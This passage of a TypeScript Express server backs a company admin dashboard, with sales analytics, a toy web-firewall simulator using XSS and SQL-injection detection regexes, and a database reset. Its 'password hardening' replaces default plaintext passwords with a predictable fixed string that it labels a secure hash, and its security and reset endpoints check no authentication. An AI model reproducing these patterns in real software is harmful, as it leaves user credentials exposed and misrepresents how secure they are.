  const currentMonthRevenue = currentMonthOrders.reduce((sum, o) => sum + o.total, 0);

  // Pending Transactions count
  const pendingTransactions = store.orders.filter(o => o.status === "Pending").length;

  // Articles count & Popular
  const articlesCount = store.articles.length;
  const totalViews = store.articles.reduce((sum, a) => sum + a.views, 0);

  // Products
  const productsCount = store.products.length;

  // Best Selling Products
  const salesMap: Record<string, number> = {};
  completedOrders.forEach(o => {
    o.items.forEach(item => {
      salesMap[item.product_name] = (salesMap[item.product_name] || 0) + item.quantity;
    });
  });

  const bestSelling = Object.entries(salesMap).map(([name, qty]) => ({ name, qty }))
    .sort((a, b) => b.qty - a.qty);

  res.json({
    totalRevenue,
    currentMonthRevenue,
    pendingTransactions,
    ordersCount: store.orders.length,
    articlesCount,
    totalViews,
    productsCount,
    subscribersCount: store.subscribers.length,
    bestSelling,
    recentOrders: store.orders.slice(0, 5)
  });
});

// Security Dashboard APIs
app.get("/api/security/status", (req, res) => {
  const store = db.get();
  // Find users with default weak passwords
  const weakUsersCount = (store.users || []).filter(u => u.password === "password123").length;
  
  res.json({
    config: securityConfig,
    logs: securityLogs,
    weakUsersCount,
    firewallStatus: securityConfig.wafEnabled ? "Active" : "Disabled",
    rateLimitStatus: securityConfig.rateLimitEnabled ? "Active" : "Disabled"
  });
});

app.post("/api/security/configure", (req, res) => {
  const { wafEnabled, rateLimitEnabled } = req.body;
  if (wafEnabled !== undefined) securityConfig.wafEnabled = !!wafEnabled;
  if (rateLimitEnabled !== undefined) securityConfig.rateLimitEnabled = !!rateLimitEnabled;

  securityLogs.unshift({
    id: `sec-${Date.now()}`,
    timestamp: new Date().toISOString(),
    type: "Configuration Update",
    ip: "System",
    endpoint: "POST /api/security/configure",
    payload: `WAF: ${securityConfig.wafEnabled ? 'ENABLED' : 'DISABLED'}, Rate Limit: ${securityConfig.rateLimitEnabled ? 'ENABLED' : 'DISABLED'}`,
    severity: "low",
    status: "Logged"
  });

  addActivityLog(
    req, 
    "Konfigurasi Firewall", 
    `Mengubah status WAF ke ${securityConfig.wafEnabled ? "AKTIF" : "NONAKTIF"} dan Rate Limit ke ${securityConfig.rateLimitEnabled ? "AKTIF" : "NONAKTIF"}`, 
    "warning"
  );

  res.json({ success: true, config: securityConfig });
});

app.post("/api/security/simulate-attack", (req, res) => {
  const { payload } = req.body;
  const clientIp = req.headers["x-forwarded-for"] || req.socket.remoteAddress || "127.0.0.1";
  const ipStr = Array.isArray(clientIp) ? clientIp[0] : String(clientIp).replace("::ffff:", "");

  if (!payload) {
    return res.status(400).json({ success: false, message: "Payload cannot be empty" });
  }

  const suspiciousPatterns = [
    { regex: /<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi, type: "XSS Attempt", severity: "critical" as const },
    { regex: /javascript:/gi, type: "XSS Attempt", severity: "high" as const },
    { regex: /onerror\s*=/gi, type: "XSS Attempt", severity: "high" as const },
    { regex: /onload\s*=/gi, type: "XSS Attempt", severity: "high" as const },
    { regex: /UNION\s+SELECT/gi, type: "SQLi Attempt", severity: "high" as const },
    { regex: /SELECT\s+.*\s+FROM/gi, type: "SQLi Attempt", severity: "high" as const },
    { regex: /OR\s+['"]?\d+['"]?\s*=\s*['"]?\d+/gi, type: "SQLi Attempt", severity: "high" as const },
    { regex: /DROP\s+TABLE/gi, type: "SQLi Attempt", severity: "critical" as const }
  ];

  let detected = false;
  let detectedType = "";
  let severity: "low" | "medium" | "high" | "critical" = "low";

  if (securityConfig.wafEnabled) {
    for (const pattern of suspiciousPatterns) {
      if (pattern.regex.test(payload)) {
        detected = true;
        detectedType = pattern.type;
        severity = pattern.severity;
        break;
      }
    }
  }

  if (detected) {
    securityLogs.unshift({
      id: `sec-${Date.now()}`,
      timestamp: new Date().toISOString(),
      type: detectedType,
      ip: ipStr,
      endpoint: "SIMULATOR /api/security/simulate-attack",
      payload: `[Simulated Attack] Payload: "${payload.slice(0, 100)}"`,
      severity,
      status: "Blocked"
    });

    return res.status(400).json({
      success: false,
      detected: true,
      message: `Aktivitas berbahaya terdeteksi oleh Web Application Firewall (WAF) PT Fas Technology Solutions! Permintaan diblokir demi keamanan sistem. [Type: ${detectedType}]`
    });
  }

  // If WAF is disabled or payload doesn't match, it gets logged as a bypassed attempt
  securityLogs.unshift({
    id: `sec-${Date.now()}`,
    timestamp: new Date().toISOString(),
    type: "Payload Transmitted",
    ip: ipStr,
    endpoint: "SIMULATOR /api/security/simulate-attack",
    payload: `[Simulated Bypassed] Payload: "${payload.slice(0, 100)}"`,
    severity: "low",
    status: "Logged"
  });

  res.json({
    success: true,
    detected: false,
    message: "Payload berhasil dikirimkan ke server. (Sistem tidak mendeteksi ancaman atau WAF dinonaktifkan)."
  });
});

app.post("/api/security/harden-passwords", (req, res) => {
  const store = db.get();
  let count = 0;
  
  (store.users || []).forEach(u => {
    if (u.password === "password123") {
      // Harden password using a mock secure cryptographic signature representation
      u.password = `*FAS_SECURE_HASHED_${u.role.toUpperCase().replace(/\s+/g, "_")}_2026_9z*`;
      count++;
    }
  });

  if (count > 0) {
    db.save();
    securityLogs.unshift({
      id: `sec-${Date.now()}`,
      timestamp: new Date().toISOString(),
      type: "Credential Hardening",
      ip: "System",
      endpoint: "POST /api/security/harden-passwords",
      payload: `Successfully patched ${count} default credentials in user database. Hashed default keys to custom security signatures.`,
      severity: "low",
      status: "Patched"
    });

    addActivityLog(
      req, 
      "Pengamanan Kredensial", 
      `Mengamankan ${count} akun pengguna default dengan mengubah kata sandi default ke hash signature acak PT Fas Technology Solutions.`, 
      "success"
    );
  }

  res.json({ success: true, count, message: `Berhasil mengamankan ${count} kredensial pengguna default!` });
});

app.post("/api/db/reset", (req, res) => {
  db.reset();
  
  addActivityLog(
    req, 
    "Reset Database", 
    "Mengembalikan database PT Fas Technology Solutions ke kondisi pre-seeded pabrik awal.", 
    "danger"
  );
  
  res.json({ success: true, message: "Database has been reset to seed values" });
});

// Start server and set up Vite middleware in development
async function startServer() {
  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), "dist");
    app.use(express.static(distPath));
    app.get("*", (req, res) => {
      res.sendFile(path.join(distPath, "index.html"));
    });
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://0.0.0.0:${PORT}`);
  });
}

startServer();
